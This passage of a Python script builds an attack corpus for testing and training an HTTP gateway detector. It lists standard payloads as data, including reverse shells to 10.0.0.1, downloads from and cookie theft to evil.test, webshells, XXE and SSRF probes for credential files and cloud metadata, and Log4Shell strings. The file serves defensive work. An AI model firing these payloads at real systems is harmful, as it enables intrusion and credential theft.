#!/usr/bin/env python3
"""Build the evaluation corpus for the Securitai HTTP gateway.

The corpus has two independent parts:

* ``modern`` — requests generated from public attack payload families
  (SQLi, XSS, command injection, traversal, SSRF, XXE, SSTI, LDAP, NoSQL,
  CRLF, open redirect, Log4Shell, Shellshock, deserialisation, webshell,
  scanner and sensitive-path traffic) plus benign traffic and hard negatives.
* ``csic`` — requests parsed from the CSIC 2010 HTTP dataset, which is real
  captured traffic against an e-commerce application and was never written by
  this project.

Every request is stored as data, not as a live socket: the same corpus is used
by ``eval_proxy.py`` (end-to-end status codes) and by the model trainer.

Usage:
  python3 scripts/attack_corpus.py --out tests/corpus/corpus.json
  python3 scripts/attack_corpus.py --out /tmp/corpus.json \
      --csic-anomalous /tmp/csic_anom.txt --csic-normal /tmp/csic_norm.txt
"""

from __future__ import annotations

import argparse
import hashlib
import json
import re
import urllib.parse
from pathlib import Path

# ---------------------------------------------------------------------------
# Payload families.  These are standard public payload patterns, not values
# produced by the detector under test.
# ---------------------------------------------------------------------------

PAYLOADS: dict[str, list[str]] = {
    "sqli": [
        "1' OR '1'='1",
        "1' OR 1=1--",
        "1\" OR \"1\"=\"1",
        "admin'--",
        "admin' #",
        "1' AND 'a'='a",
        "1' AND 1=1--",
        "1' AND 1=2--",
        "1' UNION SELECT NULL--",
        "1' UNION SELECT username,password FROM users--",
        "1 UNION ALL SELECT NULL,NULL,NULL--",
        "-1 UNION SELECT 1,@@version,3",
        "1' AND SLEEP(5)--",
        "1' WAITFOR DELAY '0:0:5'--",
        "1'; SELECT pg_sleep(5)--",
        "1' AND BENCHMARK(10000000,MD5(1))--",
        "1' OR extractvalue(1,concat(0x7e,version()))--",
        "1' AND updatexml(1,concat(0x7e,user()),1)--",
        "1' INTO OUTFILE '/var/www/shell.php'--",
        "' OR 'x' LIKE '%",
        "') OR ('1'='1",
        "1' OR TRUE--",
        "1' OR 1=1 LIMIT 1--",
        "1' UNION SELECT load_file('/etc/passwd')--",
        "1' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
        "1' OR ASCII(SUBSTRING((SELECT database()),1,1))>64--",
        "1' AND CASE WHEN 1=1 THEN 1 ELSE 0 END--",
        "1' OR EXISTS(SELECT * FROM users)--",
        "1' UNION SELECT 1,2,3,4,5,6,7,8,9,10--",
        "1' ORDER BY 100--",
        "1' GROUP BY 1 HAVING 1=1--",
        "1' OR 1=1; DROP TABLE users--",
        "1'; TRUNCATE TABLE users--",
        "1'; UPDATE users SET role='admin' WHERE id=1--",
        "1' AND 1=(SELECT 1 FROM users LIMIT 1)--",
        "1' OR 'a'='a' /*",
        "1' /*!50000UNION*/ SELECT 1,2--",
        "1' %55NION %53ELECT 1,2--",
        "1' UNION/**/SELECT/**/1,2--",
        "1' OR 0x31=0x31--",
        "1' AND CHAR(65)=CHAR(65)--",
        "1' OR CONCAT('a','b')='ab'--",
        "1' OR 1 BETWEEN 1 AND 1--",
        "1' OR 1 IN (1)--",
        "1' AND SUBSTRING(@@version,1,1)='8'--",
        "1' OR (SELECT 1)=1--",
        "1' AND ELT(1=1,1)--",
        "1' UNION SELECT password FROM users WHERE username='admin'--",
        "1' OR username LIKE 'a%'--",
        "1' AND 1=1 ORDER BY 1--",
        "1' OR '1'='1' --",
        "1' OR '1'='1' #",
        "1' OR '1'='1'/*",
        "1' OR 1=1-- -",
        "1' OR 1=1;--",
        "1' OR 1=1--+",
        "1' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
        "1' UNION SELECT 1,group_concat(table_name) FROM information_schema.tables--",
        "1' UNION SELECT 1,group_concat(column_name) FROM information_schema.columns--",
        "1' OR SLEEP(0.1)--",
        "1' RLIKE SLEEP(5)--",
        "1' OR JSON_KEYS((SELECT CONVERT((SELECT database()) USING utf8)))--",
        "1' UNION SELECT @@hostname,@@datadir--",
        "1' AND LOAD_FILE('/etc/shadow') IS NOT NULL--",
        "1' OR 1=1 UNION SELECT 1,2,3--",
        "1' UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15--",
        "1' OR 1=1 AND '1'='1",
        "1' OR 1=1 AND 1=1--",
        "1' OR 1=1 AND 1=2--",
        "1' OR 1=1 ORDER BY 1--",
        "1' OR 1=1 GROUP BY 1--",
        "1' OR 1=1 HAVING 1=1--",
        "1' OR 1=1 LIMIT 1 OFFSET 0--",
        "1' OR 1=1 UNION SELECT NULL--",
        "1' OR 1=1 UNION SELECT NULL,NULL--",
        "1' OR 1=1 UNION SELECT NULL,NULL,NULL--",
        "1' OR 1=1 UNION SELECT 1,2,3--",
        "1' OR 1=1 UNION SELECT 1,2,3,4--",
        "1' OR 1=1 UNION SELECT 1,2,3,4,5--",
        "1' OR 1=1 UNION SELECT 1,2,3,4,5,6--",
    ],
    "xss": [
        "<script>alert(1)</script>",
        "<script>alert(document.cookie)</script>",
        "<SCRIPT>alert('XSS')</SCRIPT>",
        "<script src=//evil.test/x.js></script>",
        "<img src=x onerror=alert(1)>",
        "<img src=x onerror=alert(document.domain)>",
        "<svg onload=alert(1)>",
        "<svg/onload=alert(1)>",
        "<body onload=alert(1)>",
        "<iframe src=javascript:alert(1)>",
        "<a href=javascript:alert(1)>click</a>",
        "javascript:alert(1)",
        "javascript:alert(document.cookie)",
        "\"><script>alert(1)</script>",
        "'><script>alert(1)</script>",
        "<details open ontoggle=alert(1)>",
        "<input autofocus onfocus=alert(1)>",
        "<video><source onerror=alert(1)>",
        "<audio src=x onerror=alert(1)>",
        "<marquee onstart=alert(1)>",
        "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>",
        "<svg><script>alert(1)</script></svg>",
        "<script>fetch('//evil.test?c='+document.cookie)</script>",
        "<script>new Image().src='//evil.test/'+document.cookie</script>",
        "document.location='//evil.test'",
        "onerror=alert(1)",
        "onload=alert(1)",
        "<xss autofocus tabindex=1 onfocus=alert(1)>",
        "<object data=javascript:alert(1)>",
        "<embed src=javascript:alert(1)>",
        "<form action=javascript:alert(1)><input type=submit>",
        "<isindex action=javascript:alert(1) type=image>",
        "<script>eval('ale'+'rt(1)')</script>",
        "<script>\\u0061lert(1)</script>",
        "<img src=x onerror=\\u0061lert(1)>",
        "%3Cscript%3Ealert(1)%3C/script%3E",
        "&lt;script&gt;alert(1)&lt;/script&gt;",
        "<scr<script>ipt>alert(1)</scr</script>ipt>",
        "<script>alert`1`</script>",
        "<script>setTimeout('alert(1)',0)</script>",
        "<svg><animate onbegin=alert(1) attributeName=x>",
        "<svg><set attributeName=onmouseover to=alert(1)>",
        "<body onpageshow=alert(1)>",
        "<img src=1 onerror=prompt(1)>",
        "<img src=1 onerror=confirm(1)>",
        "<script>top.location='//evil.test'</script>",
        "<script>window.open('//evil.test')</script>",
        "<script>document.write('<img src=x onerror=alert(1)>')</script>",
        "<script>localStorage.setItem('x','y')</script>",
        "<script>document.cookie='pwned=1'</script>",
        "<style>@import '//evil.test/x.css'</style>",
        "<link rel=stylesheet href=//evil.test/x.css>",
        "<meta http-equiv=refresh content='0;url=//evil.test'>",
        "<base href=//evil.test/>",
        "<script>import('//evil.test/x.js')</script>",
        "<script>eval(atob('YWxlcnQoMSk='))</script>",
        "<img src=x onerror=eval(atob('YWxlcnQoMSk='))>",
        "`<script>alert(1)</script>`",
        "<<script>script>alert(1)<</script>/script>",
        "<script >alert(1)</script >",
        "<script\n>alert(1)</script>",
        "<script>alert(1)//",
        "<script>alert(1);</script>",
        "<img src=x onerror=alert(1) onload=alert(2)>",
        "<svg onload=alert(1) onerror=alert(2)>",
        "<body onload=alert(1) onpageshow=alert(2)>",
        "<iframe srcdoc='<script>alert(1)</script>'>",
        "<object type=text/html data='data:text/html,<script>alert(1)</script>'>",
        "<script>crypto.subtle.digest('SHA-256',new TextEncoder().encode('x'))</script>",
        "<script>navigator.sendBeacon('//evil.test',document.cookie)</script>",
        "<script>WebSocket('wss://evil.test')</script>",
        "<script>indexedDB.open('x')</script>",
        "<img src=x onerror=alert(1)//>",
        "<img/src=x/onerror=alert(1)>",
        "<img src=x:alert(1) onerror=eval(src)>",
        "<svg><a xlink:href=javascript:alert(1)><text>x</text></a></svg>",
        "<math href=javascript:alert(1)>x</math>",
        "<script>alert(1)</script><script>alert(2)</script>",
    ],
    "cmdi": [
        "; id",
        "| id",
        "|| id",
        "& id",
        "&& id",
        "; whoami",
        "| whoami",
        "; uname -a",
        "| uname -a",
        "; cat /etc/passwd",
        "| cat /etc/passwd",
        "; nc -e /bin/sh 10.0.0.1 4444",
        "| bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
        "$(id)",
        "$(whoami)",
        "$(cat /etc/passwd)",
        "`id`",
        "`whoami`",
        "`cat /etc/passwd`",
        "; curl http://evil.test/x",
        "| curl http://evil.test/x",
        "; wget http://evil.test/x -O /tmp/x",
        "; chmod +x /tmp/x",
        "; /bin/sh -c id",
        "; cmd.exe /c whoami",
        "& cmd.exe /c whoami",
        "| powershell -c whoami",
        "; powershell -enc SQBFAFgA",
        "'; ping -c 3 10.0.0.1; '",
        "1; sleep 5",
        "1|sleep 5",
        "1`sleep 5`",
        "1$(sleep 5)",
        "%3Bid",
        "%7Cid",
        "%26id",
        "%24%28id%29",
        "a;id;b",
        "a|id|b",
        "a||id||b",
        "a&&id&&b",
        "a&id&b",
        "x;cat /etc/hosts",
        "x|cat /etc/hosts",
        "x;ls -la /",
        "x|ls -la /",
        "x;ps aux",
        "x|ps aux",
        "x;netstat -an",
        "x|netstat -an",
        "x;env",
        "x|env",
        "x;rm -rf /tmp/x",
        "x|tee /tmp/x",
        "x>/tmp/x",
        "x< /etc/passwd",
        "x;python3 -c 'import os;os.system(\"id\")'",
        "x;perl -e 'system(\"id\")'",
        "x;ruby -e 'system(\"id\")'",
        "x;php -r 'system(\"id\");'",
        "x;node -e 'require(\"child_process\").exec(\"id\")'",
    ],
    "traversal": [
        "../../../../etc/passwd",
        "../../../../etc/shadow",
        "../../../../etc/hosts",
        "../../../../proc/self/environ",
        "../../../../proc/self/cmdline",
        "..%2f..%2f..%2f..%2fetc%2fpasswd",
        "..%252f..%252f..%252f..%252fetc%252fpasswd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "....//....//....//etc/passwd",
        "..\\..\\..\\..\\windows\\win.ini",
        "..%5c..%5c..%5c..%5cwindows%5cwin.ini",
        "..\\..\\..\\..\\boot.ini",
        "/etc/passwd",
        "/etc/shadow",
        "/etc/hosts",
        "/proc/self/environ",
        "/var/log/apache2/access.log",
        "/var/www/html/config.php",
        "php://filter/convert.base64-encode/resource=index.php",
        "php://filter/read=convert.base64-encode/resource=/etc/passwd",
        "php://input",
        "expect://id",
        "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+",
        "file:///etc/passwd",
        "file:///c:/windows/win.ini",
        "C:\\windows\\win.ini",
        "C:/windows/win.ini",
        "WEB-INF/web.xml",
        "../../WEB-INF/web.xml",
        "../../../../../../../../../../etc/passwd",
        "..%c0%af..%c0%af..%c0%afetc/passwd",
        "..%ef%bc%8f..%ef%bc%8fetc/passwd",
        "..%5c..%5c..%5cetc%5cpasswd",
        "..%255c..%255c..%255cetc%255cpasswd",
        "../../.env",
        "../../.git/config",
        "../../../config/database.yml",
        "../../../wp-config.php",
        "../../../.aws/credentials",
        "../../../.ssh/id_rsa",
        "../../../../root/.bash_history",
        "/var/run/secrets/kubernetes.io/serviceaccount/token",
        "/proc/1/root/etc/passwd",
        "/proc/self/cwd/../../etc/passwd",
        "index.php?file=../../../../etc/passwd",
        "download?filename=..%2f..%2f..%2fetc%2fpasswd",
        "image?path=../../../../etc/passwd%00.png",
        "../../../../etc/passwd%00",
        "....\\....\\....\\etc\\passwd",
        "..\\..\\..\\..\\..\\..\\..\\..\\windows\\system32\\config\\sam",
        "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fshadow",
        "..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd%00",
        "..%5C..%5C..%5C..%5C..%5Cwindows%5Cwin.ini",
        "/.%2e/.%2e/.%2e/.%2e/etc/passwd",
        "/..%252e/..%252e/..%252e/etc/passwd",
        "/static/..%2f..%2f..%2fetc%2fpasswd",
        "/static/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
        "/files/../../../../etc/passwd",
        "/download?file=/etc/passwd",
        "/download?file=../../../etc/passwd",
        "/api/files?name=../../etc/passwd",
    ],
    "ssrf": [
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://169.254.169.254/latest/user-data",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
        "http://100.100.100.200/latest/meta-data/",
        "http://192.0.0.192/latest/meta-data/",
        "http://127.0.0.1:6379/",
        "http://127.0.0.1:9200/_cat/indices",
        "http://127.0.0.1:8500/v1/catalog/services",
        "http://127.0.0.1:2375/containers/json",
        "http://localhost:8080/admin",
        "http://localhost:22",
        "http://[::1]:80/",
        "http://0.0.0.0:8080/",
        "http://2130706433/",
        "http://0177.0.0.1/",
        "http://0x7f000001/",
        "http://127.1/",
        "http://127.0.0.1.nip.io/",
        "file:///etc/passwd",
        "file:///c:/windows/win.ini",
        "gopher://127.0.0.1:6379/_INFO",
        "gopher://127.0.0.1:25/_MAIL%20FROM",
        "dict://127.0.0.1:6379/info",
        "ftp://127.0.0.1/etc/passwd",
        "sftp://127.0.0.1/etc/passwd",
        "ldap://127.0.0.1:389/",
        "tftp://127.0.0.1/etc/passwd",
        "http://169.254.169.254/computeMetadata/v1/",
        "http://metadata/computeMetadata/v1/",
        "http://kubernetes.default.svc/api/v1/namespaces",
        "http://10.0.0.1/",
        "http://172.16.0.1/",
        "http://192.168.0.1/",
        "http://10.8.0.1/",
        "http://169.254.170.2/v2/credentials",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/role",
        "http://[fd00:ec2::254]/latest/meta-data/",
        "http://localhost:3000/api/internal",
    ],
    "xxe": [
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/shadow">]><foo>&xxe;</foo>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><foo>&xxe;</foo>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://evil.test/xxe">]><foo>&xxe;</foo>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://evil.test/xxe.dtd">%xxe;]><foo>x</foo>',
        '<!DOCTYPE data [<!ENTITY file SYSTEM "file:///etc/passwd">]><data>&file;</data>',
        '<!DOCTYPE data [<!ENTITY file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><data>&file;</data>',
        '<!DOCTYPE data [<!ENTITY file SYSTEM "file:///etc/hosts">]><data>&file;</data>',
        '<!DOCTYPE data [<!ENTITY file SYSTEM "file:///proc/self/environ">]><data>&file;</data>',
        '<!DOCTYPE data [<!ENTITY file SYSTEM "http://127.0.0.1:6379/">]><data>&file;</data>',
        '<!DOCTYPE data [<!ENTITY % remote SYSTEM "http://evil.test/evil.dtd">%remote;]><data>x</data>',
        '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ELEMENT r ANY><!ENTITY sp SYSTEM "file:///etc/passwd">]><r>&sp;</r>',
        '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;">]><lolz>&lol2;</lolz>',
        '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><foo>&xxe;</foo></soap:Body></soap:Envelope>',
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]><foo>&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "gopher://127.0.0.1:6379/_INFO">]><foo>&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///var/www/html/config.php">]><foo>&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///root/.ssh/id_rsa">]><foo>&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "jar:file:///tmp/a.jar!/x">]><foo>&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "netdoc:///etc/passwd">]><foo>&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///dev/random">]><foo>&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd" >]><foo>&xxe;</foo>',
        '<?xml version="1.0"?><!DOCTYPE foo SYSTEM "http://evil.test/foo.dtd"><foo>x</foo>',
        '<xml><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo></xml>',
        '<!DOCTYPE foo [<!ENTITY xxe PUBLIC "-//x//y" "file:///etc/passwd">]><foo>&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;&xxe;&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY a "a"><!ENTITY b "&a;&a;&a;">]><foo>&b;</foo>',
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://evil.test/">]><foo>&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo attr="&xxe;"/>',
    ],
    "ssti": [
        "{{7*7}}",
        "{{7*'7'}}",
        "{{config}}",
        "{{config.items()}}",
        "{{self.__class__.__mro__}}",
        "{{''.__class__.__mro__[1].__subclasses__()}}",
        "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
        "${7*7}",
        "${7*'7'}",
        "${T(java.lang.Runtime).getRuntime().exec('id')}",
        "${class.forName('java.lang.Runtime')}",
        "<%= 7*7 %>",
        "<%= system('id') %>",
        "<%= Runtime.getRuntime().exec('id') %>",
        "#{7*7}",
        "*{7*7}",
        "@(7*7)",
        "{7*7}",
        "{% debug %}",
        "{% for x in range(3) %}x{% endfor %}",
        "{{ lipsum.__globals__['os'].popen('id').read() }}",
        "{{ cycler.__init__.__globals__.os.popen('id').read() }}",
        "{{ joiner.__init__.__globals__.os.popen('id').read() }}",
        "{{ namespace.__init__.__globals__.os.popen('id').read() }}",
        "{{ url_for.__globals__['os'].popen('id').read() }}",
        "{{ get_flashed_messages.__globals__['os'].popen('id').read() }}",
        "{{ ''.join(['a','b']) }}",
        "{{ 7*7 }}${7*7}",
        "${7*7}{{7*7}}",
        "{{7*7}}${7*7}<%=7*7%>",
        "[% 7*7 %]",
        "${{7*7}}",
        "#{7*7}${7*7}",
    ],
    "ldap": [
        "*)(uid=*",
        "*)(objectClass=*",
        "*)(cn=*",
        "admin*",
        "admin*)((|userPassword=*",
        "*)(uid=*))(|(uid=*",
        ")(uid=*))(|(uid=*",
        "x)(|(objectClass=*",
        "*)(&(objectClass=user)(cn=admin)",
        "\\2a)(uid=*",
        "\\28uid=\\2a\\29",
        "admin)(&(password=*)",
        "*)(mail=*",
        "*)(userPassword=*",
        "|(cn=*)(sn=*)",
        "(&(uid=admin)(|(password=*)))",
        "admin)(|(password=*))",
        "*))(|(uid=*",
        "x)(|(cn=*))",
        "x)(|(objectclass=*)",
        "*)(cn=*))(|(cn=*",
        "admin*)((|(password=*",
        "\\2a\\29\\28uid=\\2a",
        "x)(&(objectClass=*)(uid=*))",
        "x)(|(uid=*)(uid=admin))",
    ],
    "nosql": [
        '{"$ne": null}',
        '{"$ne": ""}',
        '{"$gt": ""}',
        '{"$gte": ""}',
        '{"$where": "1==1"}',
        '{"$where": "this.password == this.password"}',
        '{"$regex": ".*"}',
        '{"$exists": true}',
        '{"username": {"$ne": null}, "password": {"$ne": null}}',
        '{"username": "admin", "password": {"$ne": ""}}',
        '{"$or": [{"username": "admin"}, {"username": {"$ne": null}}]}',
        '{"$and": [{"username": "admin"}, {"password": {"$ne": ""}}]}',
        '{"$nor": [{"username": "x"}]}',
        '{"username": {"$in": ["admin"]}}',
        '{"username": {"$nin": []}}',
        '{"$where": "sleep(5000)"}',
        '{"$where": "function(){return true}"}',
        '{"username": {"$regex": "^admin"}}',
        '{"$comment": "x"}',
        '{"$expr": {"$eq": [1, 1]}}',
        '{"$jsonSchema": {"required": ["password"]}}',
        'username[$ne]=null&password[$ne]=null',
        'username[$gt]=&password[$gt]=',
        'username[$regex]=.*&password[$regex]=.*',
        'username=admin&password[$ne]=x',
    ],
    "crlf": [
        "%0d%0aSet-Cookie: pwned=1",
        "%0aSet-Cookie: pwned=1",
        "%0d%0aLocation: //evil.test",
        "%0d%0aContent-Length: 0%0d%0a%0d%0aHTTP/1.1 200 OK",
        "x%0d%0aX-Injected: 1",
        "x%0aX-Injected: 1",
        "%E5%98%8A%E5%98%8DSet-Cookie: pwned=1",
        "%E5%98%8A%E5%98%8DX-Injected: 1",
        "%c0%8d%c0%8aSet-Cookie: pwned=1",
        "%0d%0a%0d%0a<script>alert(1)</script>",
        "%0d%0aHTTP/1.1 200 OK%0d%0aContent-Type: text/html%0d%0a%0d%0apwned",
        "foo%0d%0aBar: baz",
        "foo%0aBar: baz",
        "foo%0d%0a%09Bar: baz",
        "%0d%0aContent-Type: text/html",
        "%0d%0aRefresh: 0;url=//evil.test",
        "%0d%0aSet-Cookie: session=attacker",
        "%0d%0aX-Forwarded-Host: evil.test",
        "%0d%0aHost: evil.test",
        "%0d%0aContent-Length: 1",
        "%0d%0aTransfer-Encoding: chunked",
        "%0d%0aConnection: keep-alive",
        "%0d%0aX-XSS-Protection: 0",
        "%0d%0aAccess-Control-Allow-Origin: *",
        "%0d%0aSet-Cookie: pwned=1; Path=/",
    ],
    "openredirect": [
        "//evil.test",
        "//evil.test/",
        "///evil.test",
        "////evil.test",
        "http://evil.test",
        "https://evil.test",
        "https://evil.test/path",
        "//evil.test/%2f..",
        "/\\evil.test",
        "\\\\evil.test",
        "http:/evil.test",
        "https:/evil.test",
        "javascript:alert(1)",
        "data:text/html,<script>alert(1)</script>",
        "//google.com@evil.test",
        "https://good.test@evil.test",
        "//evil.test?good.test",
        "//evil.test#good.test",
        "https://evil.test\\@good.test",
        "//evil%2etest",
    ],
    "log4shell": [
        "${jndi:ldap://evil.test/a}",
        "${jndi:rmi://evil.test/a}",
        "${jndi:dns://evil.test/a}",
        "${jndi:ldaps://evil.test/a}",
        "${jndi:iiop://evil.test/a}",
        "${jndi:http://evil.test/a}",
        "${jndi:ldap://127.0.0.1:1389/a}",
        "${jndi:ldap://169.254.169.254/a}",
        "${${lower:j}ndi:ldap://evil.test/a}",
        "${${upper:j}ndi:ldap://evil.test/a}",
        "${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap://evil.test/a}",
        "${jndi:${lower:l}dap://evil.test/a}",
        "${jndi:ldap://evil.test:1389/Basic/Command/Base64/aWQ=}",
        "${jndi:ldap://evil.test/a}${jndi:ldap://evil.test/b}",
        "${jndi:ldap://evil.test/${java:version}}",
    ],
    "shellshock": [
        "() { :; }; /bin/bash -c 'id'",
        "() { :; }; echo vulnerable",
        "() { _; } >_[$($())] { echo vulnerable; }",
        "() { :;}; /bin/bash -c 'cat /etc/passwd'",
        "() { :; }; /usr/bin/curl http://evil.test/x",
        "() { :; }; /bin/bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
        "() { :; }; /usr/bin/wget http://evil.test/x",
        "() { :; }; /bin/nc -e /bin/sh 10.0.0.1 4444",
        "() { :; }; /bin/echo pwned",
        "() { :; }; /usr/bin/id",
    ],
    "deserialization": [
        'O:8:"stdClass":1:{s:4:"test";s:4:"test";}',
        'O:7:"Example":1:{s:1:"x";s:1:"y";}',
        'a:2:{i:0;s:1:"a";i:1;s:1:"b";}',
        "rO0ABXNyABdqYXZhLmxhbmcuUnVudGltZQ==",
        "aced0005737200116a6176612e6c616e672e52756e74696d65",
        "java.lang.Runtime",
        "java.lang.ProcessBuilder",
        "com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl",
        "org.apache.commons.collections4.functors.InvokerTransformer",
        "ysoserial",
        "!!python/object/apply:os.system ['id']",
        "!!python/object/new:subprocess.Popen [['id']]",
        "cos\\n.system",
        "--- !ruby/object:Gem::Installer",
        "_$$ND_FUNC$$_function(){return 1}()",
        '{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"}',
        '{"@class":"java.lang.Runtime"}',
        "PHPObjectInjection",
        "phar:///tmp/x.phar",
        "JNDI:ldap://evil.test/a",
    ],
    "scanner": [
        "sqlmap/1.8.2",
        "Nikto/2.5.0",
        "Nuclei - Open-source project",
        "nmap scripting engine",
        "masscan/1.3",
        "gobuster/3.6",
        "dirbuster/1.0",
        "wfuzz/3.1.0",
        "acunetix/14.0",
        "Nessus SOAP",
        "zgrab/0.x",
        "python-requests/2.31",
        "python-urllib/3.11",
        "Go-http-client/1.1",
        "WPScan v3.8.25",
        "joomscan/0.4.0",
        "droopescan/1.45",
        "whatweb/0.5.5",
        "dirsearch/0.4.3",
        "feroxbuster/2.10",
        "ffuf/2.1.0",
        "nuclei/3.1.0",
        "sqlmap/1.7.2#stable",
        "Burp Suite Professional",
        "OWASP ZAP/2.14.0",
        "Mozilla/5.0 (compatible; Nmap Scripting Engine)",
        "Mozilla/5.0 (compatible; Nuclei - Open-source project)",
        "Mozilla/5.0 (compatible; Nikto)",
        "python-requests/2.28.0",
        "curl/8.0.1",
    ],
    "webshell": [
        "<?php system($_GET['c']); ?>",
        "<?php eval($_POST['x']); ?>",
        "<?php passthru($_REQUEST['cmd']); ?>",
        "<?php shell_exec($_GET['cmd']); ?>",
        "<?php assert($_POST['x']); ?>",
        "<?php base64_decode('c3lzdGVt'); ?>",
        "<?php $x=create_function('',$_POST['x']); ?>",
        "<?=`$_GET[0]`?>",
        "<%@ page import=\"java.io.*\" %><% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>",
        "GIF89a<?php system($_GET['c']); ?>",
        "<?php /*GIF89a*/ system($_GET['c']); ?>",
        "PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+",
        "eval(String.fromCharCode(97,108,101,114,116,40,49,41))",
        "cmd.exe /c whoami",
        "powershell -nop -w hidden -enc SQBFAFgA",
    ],
}

# Endpoints and placements used for modern requests.
SEARCH_PATHS = ["/search", "/api/search", "/products", "/api/items"]
LOGIN_PATHS = ["/login", "/api/login", "/auth"]
UPLOAD_PATHS = ["/upload", "/api/upload", "/files/upload"]

HEADER_ATTACKS = {
    "log4shell": ["User-Agent", "X-Api-Version", "Referer", "X-Forwarded-For"],
    "shellshock": ["User-Agent", "Referer", "X-Forwarded-For"],
    "sqli": ["Cookie", "X-Forwarded-For"],
    "xss": ["User-Agent", "Referer"],
    "cmdi": ["User-Agent", "X-Forwarded-For"],
    "crlf": ["Referer", "X-Forwarded-For"],
}

# The same browser population is used for benign and malicious requests.
# Without this, a model can learn "Linux Chrome = attack" instead of learning
# the payload, and a spoofed User-Agent would defeat it.
BROWSER_UAS = [
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
]

BODY_CATEGORIES = {
    "xxe",
    "nosql",
    "deserialization",
    "webshell",
    "ssti",
    "sqli",
    "xss",
    "cmdi",
    "ldap",
}

NORMAL_REQUESTS = [
    ("GET", "/", None, None),
    ("GET", "/health", None, None),
    ("GET", "/login", None, None),
    ("GET", "/assets/app.js", None, None),
    ("GET", "/assets/main.css", None, None),
    ("GET", "/favicon.ico", None, None),
    ("GET", "/search?q=hello+world", None, None),
    ("GET", "/search?q=weather+in+seoul", None, None),
    ("GET", "/search?q=SELECT+committee+notes", None, None),
    ("GET", "/search?q=union+select+committee", None, None),
    ("GET", "/search?q=SELECT+*+FROM+notes", None, None),
    ("GET", "/search?q=drop+table+tennis+schedule", None, None),
    ("GET", "/search?q=order+by+price", None, None),
    ("GET", "/search?q=group+by+category", None, None),
    ("GET", "/search?q=1+OR+2", None, None),
    ("GET", "/search?q=1+%3D+1+math", None, None),
    ("GET", "/search?q=O%27Reilly+books", None, None),
    ("GET", "/search?q=C%2B%2B+tutorial", None, None),
    ("GET", "/search?q=%EC%95%88%EB%85%95%ED%95%98%EC%84%B8%EC%9A%94", None, None),
    ("GET", "/search?q=best+coffee+shop+near+me", None, None),
    ("GET", "/search?q=2026-11-30", None, None),
    ("GET", "/search?q=user%40example.com", None, None),
    ("GET", "/search?q=password+reset", None, None),
